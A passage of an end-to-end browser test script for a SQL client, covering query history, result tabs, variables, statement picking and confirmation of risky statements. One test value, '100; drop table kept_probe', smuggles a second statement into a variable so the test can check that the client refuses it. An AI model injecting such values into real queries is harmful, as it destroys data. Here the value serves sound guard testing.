  // Needs (e2e/steps.mjs): the aggregation and the error in the history.
  step("history: successes, errors, search and reopening without execution", { needs: ["SQLite: aggregation", "error with its position underlined"] });
  await page.getByRole("button", { name: "Query history", exact: true }).click();
  let history = page.getByRole("complementary", { name: "Query history", exact: true });
  // The four queries the steps before recorded. A step selection (e2e/steps.mjs) runs only some of
  // them: there it is what the history holds once the aggregation and the error are in it.
  let historyCount = 4;
  if (process.env.SPELAION_E2E_SELECTED) {
    await history.locator(".history-sql", { hasText: "from ordrs" }).first().waitFor();
    await history.locator(".history-sql", { hasText: "group by c.country" }).first().waitFor();
    historyCount = await history.locator(".history-entry").count();
  }
  await waitForHistoryCount(historyCount);
  const errorEntry = history.locator(".history-entry").filter({ has: page.locator(".history-sql", { hasText: "from ordrs" }) });
  await errorEntry.getByText("Error details", { exact: true }).click();
  await errorEntry.locator(".history-error", { hasText: "ordrs" }).waitFor();
  await errorEntry.getByText("0 rows returned", { exact: true }).waitFor();
  const aggregateEntry = history.locator(".history-entry").filter({ has: page.locator(".history-sql", { hasText: "group by c.country" }) });
  await aggregateEntry.getByText("6 rows returned", { exact: true }).waitFor();
  assert.match(await aggregateEntry.locator(".history-meta").innerText(), /\d+ ms/);
  assert.ok(await aggregateEntry.locator("time").getAttribute("datetime"));
  await history.getByRole("textbox", { name: "Search query history" }).fill("ORDRS");
  await waitForHistoryCount(1);
  await history.getByText("Error details", { exact: true }).click();
  await history.locator(".history-error", { hasText: "ordrs" }).waitFor();
  await history.getByRole("textbox", { name: "Search query history" }).fill("round");
  await waitForHistoryCount(1);
  await history.locator(".history-sql", { hasText: "group by c.country" }).waitFor();
  const reopenedSql = await history.locator(".history-sql").innerText();
  const tabsBefore = await page.getByRole("tab").count();
  await shot("05a-history");
  await history.getByRole("button", { name: "Open in new tab" }).click();
  panel = page.locator(".tab-panel:not([hidden])");
  assert.equal(await page.getByRole("tab").count(), tabsBefore + 1);
  assert.equal(await panel.locator(".cm-content").innerText(), reopenedSql);
  await panel.getByText("Disconnected", { exact: true }).waitFor();
  await panel.getByText("Write a query and press Ctrl+Enter.", { exact: true }).waitFor();
  assert.equal(await panel.locator(".grid-host").count(), 0);
  await page.getByRole("button", { name: "Query history", exact: true }).click();
  await waitForHistoryCount(historyCount);
  await page.getByRole("button", { name: "Close query history" }).click();

  // Needs (e2e/steps.mjs): on the Shop query tab of the error step, as the history step leaves it
  // (reopened and disconnected, so its toolbar has no Auto-commit checkbox).
  step("history disabled: successful and failed SQL leave no entries", { needs: ["error with its position underlined", "history: successes, errors, search"] });
  await setHistorySaving("Shop (SQLite)", false, "sdb-102-history-option");
  assert.equal(await panel.getByRole("checkbox").count(), 0, "the editor toolbar no longer has the history checkbox");
  await replaceQuery(panel, "select 'private_history_marker' as secret;");
  await run(panel);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await panel.locator(".editor-action-run[data-run-target]").waitFor();
  await replaceQuery(panel, "select private_error_marker from no_history_private_table;");
  await run(panel);
  await panel.locator(".messages", { hasText: "no_history_private_table" }).waitFor();
  await panel.locator(".editor-action-run[data-run-target]").waitFor();
  await page.getByRole("button", { name: "Query history", exact: true }).click();
  await waitForHistoryCount(historyCount);
  await history.getByRole("textbox", { name: "Search query history" }).fill("private");
  await history.getByText("No matching queries.", { exact: true }).waitFor();
  await shot("05b-history-disabled");
  await page.getByRole("button", { name: "Close query history" }).click();

  // Needs (e2e/steps.mjs): on the Shop query tab of the error step.
  step("Ctrl+Enter runs the statement under the cursor, Ctrl+Shift+Enter all of them", { needs: ["history: successes, error", "error with its position underlined"] });
  await replaceQuery(panel, "select 'first' as which;\nselect 'second;' as which;\n\n-- the third\nselect 'third' as which");
  // The active result's id, as its result tab carries it (`null` with none).
  const activeResult = () =>
    page.evaluate(() => document.querySelector(".tab-panel:not([hidden]) .result-tab-item.active")?.getAttribute("data-result") ?? null);
  // A run replaces the result and its grid: a click and a Ctrl+C sent while the old grid goes
  // away reach no grid, and the copy never comes (SDB-417). So wait until the run is over and
  // its own result, with another id than `before`, is the one shown with all of its row.
  const newResultShown = async (before) => {
    await page.waitForFunction(([old, rows]) => {
      const tab = document.querySelector(".tab-panel:not([hidden])");
      const active = tab?.querySelector(".result-tab-item.active")?.getAttribute("data-result") ?? null;
      const count = tab?.querySelector(rows)?.textContent ?? "";
      return active !== null && active !== old && /^1 row(?! \(loading\))/.test(count) && tab?.querySelector(".editor-action-cancel") === null;
    }, [before, ROWS]);
  };
  // The first cell of the grid shown, copied with Ctrl+C.
  const firstCell = async () => {
    const grid = panel.locator(".grid-scroller");
    // The run has ended (its cancel button is gone) and the grid is on screen: a grid that
    // a running statement is about to replace is not clicked (SDB-624).
    await panel.locator(".editor-action-cancel").waitFor({ state: "detached" });
    await grid.waitFor({ state: "visible" });
    const box = await settledBox(grid);
    const before = await page.evaluate(() => window.__copied.length);
    await page.mouse.click(box.x + 80, box.y + 34 + 12);
    await page.keyboard.press("Control+c");
    await page.waitForFunction((n) => window.__copied.length > n, before, { timeout: 30_000 });
    return (await page.evaluate(() => window.__copied[window.__copied.length - 1])).trimEnd();
  };
  // The first cell of the grid shown, clicked, once the grid announces it with `expected` as its
  // value (as SDB-619 waits): the grid writes the announcement only when the core has answered
  // the cell's value, and points at it then. The run has ended and its grid is the one on
  // screen before the click (SDB-624), so no new result replaces it after; a grid that went away
  // all the same fails here, with the timeout, instead of being clicked again.
  const firstCellShows = async (expected) => {
    const grid = panel.locator(".grid-scroller");
    await panel.locator(".editor-action-cancel").waitFor({ state: "detached" });
    await grid.waitFor({ state: "visible" });
    const box = await settledBox(grid);
    const handle = await grid.elementHandle();
    await page.mouse.click(box.x + 80, box.y + 34 + 12);
    await page.waitForFunction(([el, value]) => {
      const id = el.isConnected ? el.getAttribute("aria-activedescendant") : null;
      const said = id === null ? "" : (document.getElementById(id)?.textContent ?? "");
      return said.startsWith("Row 1, ") && said.endsWith(`): ${value}`);
    }, [handle, expected]);
  };
  const sqlEditor = panel.locator(".cm-content");
  await sqlEditor.click();
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("ArrowDown");
  await page.keyboard.press("End");
  const beforeSecond = await activeResult();
  await page.keyboard.press("Control+Enter");
  await panel.locator(".cm-ran", { hasText: "select 'second;' as which" }).waitFor();
  await shot("05c-statement-under-cursor");
  await newResultShown(beforeSecond);
  assert.equal(await panel.locator(".result-tabs button", { hasText: /^Result/ }).count(), 1);
  assert.equal(await firstCell(), "second;");
  await sqlEditor.click();
  await page.keyboard.press("Control+End");
  // The status line already says "1 row" from the previous run: the new result's id tells.
  const beforeThird = await activeResult();
  await page.keyboard.press("Control+Enter");
  await panel.locator(".editor-action-run[data-run-target]").waitFor();
  await page.waitForFunction(() => document.querySelector(".cm-ran")?.textContent?.includes("-- the third"));
  await newResultShown(beforeThird);
  assert.equal(await firstCell(), "third");

  // Needs (e2e/steps.mjs): on the three statements the step before wrote.
  step("editor toolbar: run the current statement or selection, and run the whole script", { needs: ["Ctrl+Enter runs the statement under the cursor, Ctrl+Shift+Enter all of them"] });
  const actions = panel.getByRole("toolbar", { name: "Query actions" });
  // The Run button is named by what it will send (SDB-379): here, the statement under the cursor.
  await actions.getByRole("button", { name: "Run statement", exact: true }).waitFor();
  assert.deepEqual(await actions.getByRole("button").evaluateAll((buttons) => buttons.map((button) => button.getAttribute("aria-label"))), ["Run statement", "Run script", "Run options", "Explain query", "Editor actions", "Format", "Save", "Save as file"]);
  for (const button of await actions.getByRole("button").all()) assert.ok(await button.getAttribute("title"));
  await sqlEditor.click();
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("ArrowDown");
  await page.keyboard.press("End");
  // The last run's statement started with the comment "-- the third": the core named its
  // result tab from it (SDB-378).
  let previousResult = await panel.getByRole("button", { name: /^the third(?! \w)/ }).elementHandle();
  await actions.locator(".editor-action-run[data-run-target]").click();
  await page.waitForFunction((button) => !button.isConnected, previousResult);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await firstCellShows("second;");
  assert.equal(await panel.locator(".result-tabs button", { hasText: /^Result/ }).count(), 1);
  await sqlEditor.click();
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("Shift+End");
  previousResult = await panel.getByRole("button", { name: /^Result 1(?!\d)/ }).elementHandle();
  await actions.locator(".editor-action-run[data-run-target]").click();
  await page.waitForFunction((button) => !button.isConnected, previousResult);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await firstCellShows("first");
  await sqlEditor.click();
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("Shift+End");
  await actions.getByRole("button", { name: "Run script", exact: true }).click();
  await panel.locator(".result-tabs button", { hasText: "the third" }).waitFor();
  await sqlEditor.click();
  // The results of the run before stay until the core says this run replaced them (its
  // first event): wait for that tab to go, then for the new one.
  const thirdBefore = await panel.locator(".result-tabs button", { hasText: "the third" }).elementHandle();
  await page.keyboard.press("Control+Shift+Enter");
  await page.waitForFunction((tab) => !tab.isConnected, thirdBefore);
  await panel.locator(".result-tabs button", { hasText: "the third" }).waitFor();
  await panel.locator(".editor-action-run[data-run-target]").waitFor();

  // Needs (e2e/steps.mjs): on the script the steps before left.
  step("kept results: run into a new result tab, pin one, run again, rename and re-run (SDB-378)", { needs: ["editor toolbar: run the current statement or selection, and run the whole script"] });
  {
    const threeStatements = await sqlEditor.innerText();
    const tabNames = () => panel.locator(".result-tab-name").allInnerTexts();
    const resultTab = (name) => panel.locator(".result-tab-item").filter({ has: page.locator(".result-tab-name", { hasText: new RegExp(`^${name}$`) }) });
    // The grid of the result shown, once it shows this value in its first cell.
    const cellIs = (expected) => firstCellShows(expected);
    const tabMenu = (name) => page.getByRole("menu", { name: `Actions of ${name}`, exact: true });
    // The run has ended (Run is back in place of Cancel). Wait for the run's result tab first:
    // the button is also there before the run starts.
    const ran = () => panel.locator(".editor-action-run[data-run-target]").waitFor();
    // A statement that starts with a comment line names its result tab (the core reads it).
    await replaceQuery(panel, "create temp table kept_probe (n integer);\ninsert into kept_probe values (1);\n-- Before\nselect n from kept_probe");
    await run(panel);
    await resultTab("Before").waitFor();
    await ran();
    assert.deepEqual(await tabNames(), ["Before"]);
    await cellIs("1");
    // Alt+Enter runs the statement into a new result tab, next to the one already there.
    await replaceQuery(panel, "select n * 100 as n from kept_probe");
    await page.keyboard.press("Alt+Enter");
    await resultTab("Result 2").waitFor();
    await ran();
    assert.deepEqual(await tabNames(), ["Before", "Result 2"]);
    await cellIs("100");
    // Pin the first one from its menu: every item is a command of the registry.
    await resultTab("Before").locator(".result-tab").click({ button: "right" });
    assert.deepEqual(
      await tabMenu("Before").getByRole("menuitem").evaluateAll((items) => items.map((item) => item.firstElementChild.textContent)),
      ["Run this result's query again", "Pin result", "Rename result…", "Close result"],
    );
    await tabMenu("Before").getByRole("menuitem", { name: "Pin result" }).click();
    await panel.locator('.result-tab-item[data-pinned="true"]', { hasText: "Before" }).waitFor();
    assert.match(await resultTab("Before").locator(".result-tab").getAttribute("title"), /pinned/);
    await shot("05d-kept-results-light");
    await setTheme("dark", "dark");
    await shot("05d-kept-results-dark");
    await setTheme("light", "light");
    // The data changes and a run replaces the results: the pinned one stays, unchanged.
    await replaceQuery(panel, "update kept_probe set n = 2 where n = 1;\nselect n from kept_probe");
    const replaced = await resultTab("Result 2").elementHandle();
    await run(panel);
    await page.waitForFunction((tab) => !tab.isConnected, replaced);
    await resultTab("Result 2").waitFor();
    await ran();
    await cellIs("2");
    assert.deepEqual(await tabNames(), ["Before", "Result 2"]);
    await resultTab("Before").locator(".result-tab").click();
    await cellIs("1");
    assert.equal(await panel.locator('.result-tab-item[data-pinned="true"]').count(), 1);
    // F2 renames the focused result tab; the core keeps the name.
    await resultTab("Result 2").locator(".result-tab").focus();
    await page.keyboard.press("F2");
    const renameResult = page.getByRole("dialog", { name: "Rename result", exact: true });
    await renameResult.getByLabel("Name").fill("  After the update ");
    await renameResult.getByRole("button", { name: "Rename", exact: true }).click();
    await renameResult.waitFor({ state: "detached" });
    await resultTab("After the update").waitFor();
    assert.deepEqual(await tabNames(), ["Before", "After the update"]);
    // The name the user gave can be taken off (SDB-407): Reset name, only on such a name (the
    // menu of "Before", named by its comment, has none), gives "Result 2" back.
    await resultTab("After the update").locator(".result-tab").click({ button: "right" });
    assert.deepEqual(
      await tabMenu("After the update").getByRole("menuitem").evaluateAll((items) => items.map((item) => item.firstElementChild.textContent)),
      ["Run this result's query again", "Pin result", "Rename result…", "Reset name", "Close result"],
    );
    await tabMenu("After the update").getByRole("menuitem", { name: "Reset name" }).click();
    await resultTab("Result 2").waitFor();
    assert.deepEqual(await tabNames(), ["Before", "Result 2"]);
    await resultTab("Result 2").locator(".result-tab").click({ button: "right" });
    assert.equal(await tabMenu("Result 2").getByRole("menuitem", { name: "Reset name" }).count(), 0);
    await page.keyboard.press("Escape");
    await tabMenu("Result 2").waitFor({ state: "detached" });
    await resultTab("Result 2").locator(".result-tab").focus();
    await page.keyboard.press("F2");
    await renameResult.getByLabel("Name").fill("After the update");
    await renameResult.getByRole("button", { name: "Rename", exact: true }).click();
    await renameResult.waitFor({ state: "detached" });
    await resultTab("After the update").waitFor();
    // The pinned result's query again, from its menu (Shift+F10), into that same tab: it reads
    // the new value and keeps its place, its name and its pin.
    await resultTab("Before").locator(".result-tab").focus();
    await page.keyboard.press("Shift+F10");
    await tabMenu("Before").getByRole("menuitem", { name: "Unpin result" }).waitFor();
    const beforeRerun = await resultTab("Before").getAttribute("data-result");
    await tabMenu("Before").getByRole("menuitem", { name: "Run this result's query again" }).click();
    // The old rows stay until the new result starts: wait for the tab to hold the new one.
    await page.waitForFunction((old) => {
      const tab = [...document.querySelectorAll(".tab-panel:not([hidden]) .result-tab-item")].find((item) => item.querySelector(".result-tab-name")?.textContent === "Before");
      return tab && tab.getAttribute("data-result") !== old;
    }, beforeRerun);
    await panel.locator(".editor-action-run[data-run-target]").waitFor();
    await cellIs("2");
    assert.deepEqual(await tabNames(), ["Before", "After the update"]);
    assert.equal(await panel.locator('.result-tab-item[data-pinned="true"]', { hasText: "Before" }).count(), 1);
    assert.equal(await panel.locator(".result-tab-item.active .result-tab-name").innerText(), "Before");
    // Closing a pinned result frees it; the next run then replaces what is left.
    await panel.getByRole("button", { name: "Close Before", exact: true }).click();
    await resultTab("Before").waitFor({ state: "detached" });
    assert.deepEqual(await tabNames(), ["After the update"]);
    // The number of result tabs an editor tab keeps is a setting: past it, the oldest one
    // that is not pinned is closed.
    const keepResultTabs = async (count) => {
      await withSettings("appearance", async (settings) => {
        const kept = settings.locator('input[name="resultTabs"]');
        await kept.fill(String(count));
        await kept.press("Enter");
        await page.waitForFunction((value) => {
          const input = document.querySelector('input[name="resultTabs"]');
          return input?.value === value && !input.matches(":disabled");
        }, String(count));
      });
    };
    await keepResultTabs(2);
    await replaceQuery(panel, "select 'one' as kept");
    await page.keyboard.press("Alt+Enter");
    await resultTab("Result 2").waitFor();
    await ran();
    await cellIs("one");
    assert.deepEqual(await tabNames(), ["After the update", "Result 2"]);
    await replaceQuery(panel, "select 'two' as kept");
    await page.keyboard.press("Alt+Enter");
    await resultTab("After the update").waitFor({ state: "detached" });
    await ran();
    await cellIs("two");
    assert.deepEqual(await tabNames(), ["Result 1", "Result 2"]);
    await keepResultTabs(20);
    await replaceQuery(panel, threeStatements);
    await run(panel);
    await panel.locator(".result-tabs button", { hasText: "the third" }).waitFor();
    assert.deepEqual(await tabNames(), ["Result 1", "Result 2", "the third"]);
  }

  // Needs (e2e/steps.mjs): on the script the steps before left.
  step("variables: ${name} of the tab and of the connection, asked when unset, and a remembered :name parameter (SDB-383)", { needs: ["kept results: run into a new result tab, pin one, run again, rename and re-run (SDB-378)"] });
  {
    const scriptBefore = await sqlEditor.innerText();
    const ended = () => panel.locator(".editor-action-run[data-run-target]").waitFor();
    const cellIs = (expected) => firstCellShows(expected);
    const variables = page.getByRole("dialog", { name: "Variables", exact: true });
    const openVariables = async () => {
      // In the editor menu's Run submenu (SDB-438).
      await actions.getByRole("button", { name: "Editor actions", exact: true }).click();
      await page.getByRole("menuitem", { name: "Run ▸", exact: true }).click();
      await page.getByRole("menuitem", { name: "Variables…", exact: true }).click();
      await variables.waitFor();
    };
    const addVariable = async (name, value, scope) => {
      await variables.locator('input[name="variableName"]').fill(name);
      await variables.locator('input[name="variableValue"]').fill(value);
      await variables.locator('select[name="variableScope"]').selectOption(scope);
      await variables.getByRole("button", { name: "Add variable", exact: true }).click();
    };
    const valueOf = (scope, name) => variables.locator(`.variables-list[data-scope="${scope}"] li`, { hasText: `\${${name}}` }).locator("input");
    // One variable for this tab, one saved for the connection; a name that is not one is
    // refused by the core (the connection files' ${env:…} means nothing here).
    await openVariables();
    await addVariable("smoke_a", "40", "tab");
    await valueOf("tab", "smoke_a").waitFor();
    await addVariable("smoke_b", "2", "connection");
    await valueOf("connection", "smoke_b").waitFor();
    assert.equal(await valueOf("connection", "smoke_b").inputValue(), "2");
    await addVariable("env:HOME", "x", "tab");
    await variables.getByRole("alert").filter({ hasText: "A name is a letter or _" }).waitFor();
    assert.equal(await variables.locator('.variables-list[data-scope="tab"] li').count(), 1);
    await shot("05f-variables-light");
    await variables.getByRole("button", { name: "Close", exact: true }).click();
    await variables.waitFor({ state: "detached" });
    await setTheme("dark", "dark");
    await openVariables();
    await shot("05f-variables-dark");
    await variables.getByRole("button", { name: "Close", exact: true }).click();
    await variables.waitFor({ state: "detached" });
    await setTheme("light", "light");
    // A variable without a value is asked for, then the :name parameter; in a string the
    // ${name} is left as written.
    await replaceQuery(panel, "select ${smoke_a} + ${smoke_b} + ${smoke_c} as total, :smoke_p as p, '${smoke_a}' as untouched");
    const asksVariables = page.getByRole("dialog", { name: "Values for the variables", exact: true });
    const asksParams = page.getByRole("dialog", { name: "Query parameters", exact: true });
    await run(panel);
    await asksVariables.waitFor();
    assert.deepEqual(await asksVariables.locator(".params-list .field span").allInnerTexts(), ["${smoke_c}"]);
    await asksVariables.locator(".params-list input").fill("100");
    await asksVariables.getByRole("button", { name: "Run", exact: true }).click();
    await asksParams.waitFor();
    assert.deepEqual(await asksParams.locator(".params-list .field span").allInnerTexts(), [":smoke_p"]);
    await asksParams.locator(".params-list input").fill("remembered");
    await asksParams.getByRole("button", { name: "Run", exact: true }).click();
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    await ended();
    await cellIs("142");
    // Run it again: the variable asked before is kept for the tab, and the parameter's last
    // value is offered.
    await run(panel);
    await asksParams.waitFor();
    assert.equal(await asksVariables.count(), 0);
    assert.equal(await asksParams.locator(".params-list input").inputValue(), "remembered");
    await asksParams.getByRole("button", { name: "Run", exact: true }).click();
    await asksParams.waitFor({ state: "detached" });
    await ended();
    await cellIs("142");
    // The dialog lists what the tab remembers; the saved value changes what the next run reads.
    await openVariables();
    await valueOf("tab", "smoke_c").waitFor();
    assert.equal(await variables.locator('.variables-list[data-scope="params"] li').innerText().then((text) => text.replace(/\s+/g, " ").trim()), ":smoke_p remembered");
    await valueOf("connection", "smoke_b").fill("3");
    await valueOf("connection", "smoke_b").press("Enter");
    await page.waitForFunction(() => document.querySelector('.variables-list[data-scope="connection"] input')?.defaultValue === "3");
    // A value that would end the statement and start another is refused by the core.
    await valueOf("tab", "smoke_c").fill("100; drop table kept_probe");
    await valueOf("tab", "smoke_c").press("Enter");
    await variables.getByRole("button", { name: "Close", exact: true }).click();
    await run(panel);
    await panel.locator(".messages", { hasText: "would end its statement or start another one" }).waitFor();
    assert.equal(await asksParams.count(), 0, "nothing is asked, checked or run after a refused value");
    // The guard reads the statement with its values: an empty filter makes a DELETE without WHERE.
    await replaceQuery(panel, "delete from kept_probe ${smoke_filter}");
    await run(panel);
    await asksVariables.waitFor();
    await asksVariables.getByRole("button", { name: "Run", exact: true }).click();
    const variableRisk = page.getByRole("dialog", { name: "Run these statements?" });
    await variableRisk.getByText("DELETE without WHERE: deletes every row").waitFor();
    assert.equal(await variableRisk.locator(".risk-list pre").innerText(), "delete from kept_probe");
    await page.keyboard.press("Enter");
    await variableRisk.waitFor({ state: "detached" });
    // The script of the steps that follow, and its three results.
    await replaceQuery(panel, scriptBefore);
    await run(panel);
    await panel.locator(".result-tabs .result-tab").nth(2).waitFor();
    await ended();
  }

  // Needs (e2e/steps.mjs): on the script the steps before left.
  step("run says what it will run: a statement, the selection or the script (SDB-379)", { needs: ["variables: ${name} of the tab and of the connection, asked when unset, and a remembered :name parameter (SDB-383)"] });
  // The name and the tooltip come from the core's answer for the cursor and the selection.
  const runButton = actions.locator(".editor-action-run[data-run-target]");
  const runIsNamed = async (name, target, title) => {
    await actions.locator(`.editor-action-run[data-run-target="${target}"][aria-label="${name}"]`).waitFor();
    assert.equal(await runButton.getAttribute("title"), title);
  };
  await sqlEditor.click();
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("ArrowDown");
  await runIsNamed("Run statement", "statement", "Run statement (Ctrl+Enter)");
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("Shift+End");
  await runIsNamed("Run selection", "selection", "Run selection (Ctrl+Enter)");
  await page.keyboard.press("Control+A");
  await runIsNamed("Run selection…", "selection", "Run selection: choose among its 3 statements (Ctrl+Enter)");

  // Needs (e2e/steps.mjs): on the script the steps before left.
  step("statement picker: one of three selected statements by its number, some of them, all, or none", { needs: ["run says what it will run: a statement, the selection or the script (SDB-379)"] });
  // Result tabs by position: the third statement starts with the comment "-- the third",
  // which names its tab (SDB-378), so a tab is not always called "Result N".
  const resultTabs = panel.locator(".result-tabs .result-tab");
  const firstCellIs = (value) => firstCellShows(value);
  const picker = page.getByRole("dialog", { name: "Run which statements?" });
  await runButton.click();
  await picker.waitFor();
  assert.equal(await picker.locator(".pick-list li").count(), 3);
  assert.match(await picker.locator(".pick-list li").nth(1).innerText(), /^2\s*select 'second;' as which$/);
  // "Run all" has the focus: Enter runs what Run ran before the picker existed.
  assert.equal(await page.evaluate(() => document.activeElement?.textContent), "Run all 3");
  assert.ok(await picker.getByRole("button", { name: "Run 0 statements", exact: true }).isDisabled());
  await shot("sdb-379-statement-picker-light");
  await darkShot("sdb-379-statement-picker-dark");
  // 2 runs the second statement alone.
  await page.keyboard.press("2");
  await picker.waitFor({ state: "detached" });
  await resultTabs.nth(1).waitFor({ state: "detached" });
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await firstCellIs("second;");
  assert.equal(await resultTabs.count(), 1);
  // The first and the third, ticked: the second one, between them, does not run.
  await sqlEditor.click();
  await page.keyboard.press("Control+A");
  await page.keyboard.press("Control+Enter");
  await picker.waitFor();
  await picker.getByRole("checkbox").nth(0).check();
  await picker.getByRole("checkbox").nth(2).check();
  await picker.getByRole("button", { name: "Run 2 statements", exact: true }).click();
  await picker.waitFor({ state: "detached" });
  await resultTabs.nth(1).waitFor();
  await panel.locator(".statusline", { hasText: "2 OK, 0 failed, 0 not run" }).waitFor();
  assert.equal(await resultTabs.count(), 2);
  await firstCellIs("first");
  await resultTabs.nth(1).click();
  await firstCellIs("third");
  // Escape runs nothing; Enter runs the three.
  await sqlEditor.click();
  await page.keyboard.press("Control+A");
  await page.keyboard.press("Control+Enter");
  await picker.waitFor();
  await page.keyboard.press("Escape");
  await picker.waitFor({ state: "detached" });
  assert.equal(await resultTabs.count(), 2);
  await sqlEditor.click();
  await page.keyboard.press("Control+A");
  await page.keyboard.press("Control+Enter");
  await picker.waitFor();
  await page.keyboard.press("Enter");
  await picker.waitFor({ state: "detached" });
  await resultTabs.nth(2).waitFor();
  assert.equal(await resultTabs.nth(2).locator(".result-tab-name").innerText(), "the third");

  // Needs (e2e/steps.mjs): on the three statements the steps before left.
  step("run from the cursor to the end: the second and third statements, by its shortcut and from the menu", { needs: ["statement picker: one of three selected statements by its number, some of them, all, or none"] });
  await sqlEditor.click();
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("ArrowDown");
  await page.keyboard.press("Control+Alt+Enter");
  await resultTabs.nth(2).waitFor({ state: "detached" });
  await panel.locator(".statusline", { hasText: "2 OK, 0 failed, 0 not run" }).waitFor();
  assert.equal(await resultTabs.count(), 2);
  await firstCellIs("second;");
  await sqlEditor.click();
  await page.keyboard.press("Control+End");
  await actions.getByRole("button", { name: "Editor actions", exact: true }).click();
  await page.getByRole("menuitem", { name: "Run ▸", exact: true }).click();
  const fromCursor = page.getByRole("menuitem", { name: "Run from the cursor to the end", exact: true });
  assert.equal(await fromCursor.locator(".menu-shortcut").innerText(), "Ctrl+Alt+Enter");
  await fromCursor.click();
  await resultTabs.nth(1).waitFor({ state: "detached" });
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await firstCellIs("third");

  // Needs (e2e/steps.mjs): on the Shop query tab of the error step.
  step("run with no connection: only the whole script can be sent, and the button says so", { needs: ["history: successes, error", "error with its position underlined"] });
  const tabsWithEditor = await page.getByRole("tab").count();
  await page.keyboard.press("Control+t");
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length === count + 1, tabsWithEditor);
  const unconnected = page.locator(".tab-panel:not([hidden])");
  await unconnected.getByRole("combobox", { name: "Connection", exact: true }).selectOption("");
  await unconnected.locator('.editor-action-run[data-run-target="script"][aria-label="Run script"]').waitFor();
  assert.equal(await unconnected.locator(".editor-action-run[data-run-target]").getAttribute("title"), "Run script (Ctrl+Enter)");
  await page.keyboard.press("Control+w");
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length === count, tabsWithEditor);
  assert.match(await panel.locator(".cm-content").innerText(), /select 'second;' as which/);
  // The whole script again: the next step starts from its three results.
  await run(panel);
  await resultTabs.nth(2).waitFor();
  await panel.locator(".editor-action-run[data-run-target]").waitFor();

  // Needs (e2e/steps.mjs): on the Shop query tab of the error step.
  step("risky statements: the core asks before a DELETE without WHERE runs", { needs: ["history: successes, error", "error with its position underlined"] });
  await replaceQuery(panel, "create temp table scratch (x);\ninsert into scratch values (1), (2);\ndelete from scratch;");
  await run(panel);
  let risk = page.getByRole("dialog", { name: "Run these statements?" });
  await risk.getByText("DELETE without WHERE: deletes every row").waitFor();
  assert.equal(await risk.locator(".risk-list li").count(), 1);
  assert.equal(await risk.locator(".risk-list pre").innerText(), "delete from scratch");
  // Cancel has the focus, so a reflex Enter does not run it.
  await page.keyboard.press("Enter");
  await risk.waitFor({ state: "detached" });
  await panel.locator(".result-tabs button", { hasText: "the third" }).waitFor();
  // A personal pause before "Run anyway" (Settings → Scripts): the button counts down first.
  await withSettings("scripts", async (settings) => {
    const delay = settings.locator('input[name="scriptConfirmDelay"]');
    await delay.fill("2");
    await delay.press("Enter");
    await page.waitForFunction(() => !document.querySelector('input[name="scriptConfirmDelay"]')?.matches(":disabled"));
  });
  await actions.getByRole("button", { name: "Run script", exact: true }).click();
  risk = page.getByRole("dialog", { name: "Run these statements?" });
  const runAnyway = risk.getByRole("button", { name: /^Run anyway/ });
  assert.match(await runAnyway.innerText(), /^Run anyway \([12]\)$/);
  assert.ok(await runAnyway.isDisabled(), "disabled during the pause");
  await shot("sdb-13-run-anyway-pause");
  await risk.getByRole("button", { name: "Run anyway", exact: true }).waitFor();
  await shot("05d-risky-statements");
  await risk.getByRole("button", { name: "Run anyway", exact: true }).click();
  await risk.waitFor({ state: "detached" });
  await withSettings("scripts", async (settings) => {
    const delay = settings.locator('input[name="scriptConfirmDelay"]');
    await delay.fill("0");
    await delay.press("Enter");
    await page.waitForFunction(() => !document.querySelector('input[name="scriptConfirmDelay"]')?.matches(":disabled"));
  });
  await panel.getByText("Statement 3: 2 rows", { exact: false }).waitFor();

  // Needs (e2e/steps.mjs): on the Shop query tab of the error step.
  step("script runs: continue, ask (skip, stop), the summary, and the guard in every mode", { needs: ["history: successes, error", "error with its position underlined"] });
  // The tab's run options choose; the core runs the statements and counts them (ADR-035).
  async function runOptions(choose) {
    await actions.getByRole("button", { name: "Run options" }).click();
    const options = page.getByRole("dialog", { name: "Run options for this tab" });
    await options.waitFor();
    await choose(options);
    await page.keyboard.press("Escape");
    await options.waitFor({ state: "detached" });
  }
  async function showMessages() {
    await panel.locator(".result-tabs button", { hasText: /^Messages/ }).click();
  }
  await runOptions((options) => options.getByRole("radio", { name: "Continue", exact: true }).check());
  assert.match(await actions.getByRole("button", { name: "Run options" }).getAttribute("title"), /Continue/);
  await replaceQuery(panel, "create temp table runs (id integer primary key);\ninsert into runs values (1);\ninsert into runs values (1);\ninsert into runs values (2);\nselect count(*) from runs;");
  await run(panel);
  await panel.locator(".statusline", { hasText: "4 OK, 1 failed, 0 not run" }).waitFor();
  await showMessages();
  await panel.getByText("Statement 3: UNIQUE constraint failed", { exact: false }).waitFor();
  await panel.getByText("5 statements: 4 OK, 1 failed, 0 not run", { exact: false }).waitFor();
  await panel.getByText("Statement 4: 1 row (", { exact: false }).waitFor();
  assert.ok(await panel.getByText(/ms execute, \d+ ms fetch/).first().isVisible(), "timing split into execute and fetch");
  // Continue never skips the confirmation of a risky statement.
  await replaceQuery(panel, "delete from runs;\nselect 1;");
  await run(panel);
  risk = page.getByRole("dialog", { name: "Run these statements?" });
  await risk.getByText("DELETE without WHERE: deletes every row").waitFor();
  await risk.getByRole("button", { name: "Cancel" }).click();
  await risk.waitFor({ state: "detached" });
  // Ask: the run pauses on the error and waits for the answer.
  await runOptions((options) => options.getByRole("radio", { name: "Ask", exact: true }).check());
  await replaceQuery(panel, "insert into runs values (2);\nselect 1;\nselect 2;");
  await run(panel);
  let paused = page.getByRole("dialog", { name: "Statement 1 failed" });
  await paused.getByText("2 statements after it have not run yet.").waitFor();
  await paused.getByText("UNIQUE constraint failed", { exact: false }).waitFor();
  // The core's run state says where it waits (SDB-370).
  await panel.locator(".result-run-progress", { hasText: "Paused at statement 1" }).waitFor();
  await shot("05e-script-error-ask");
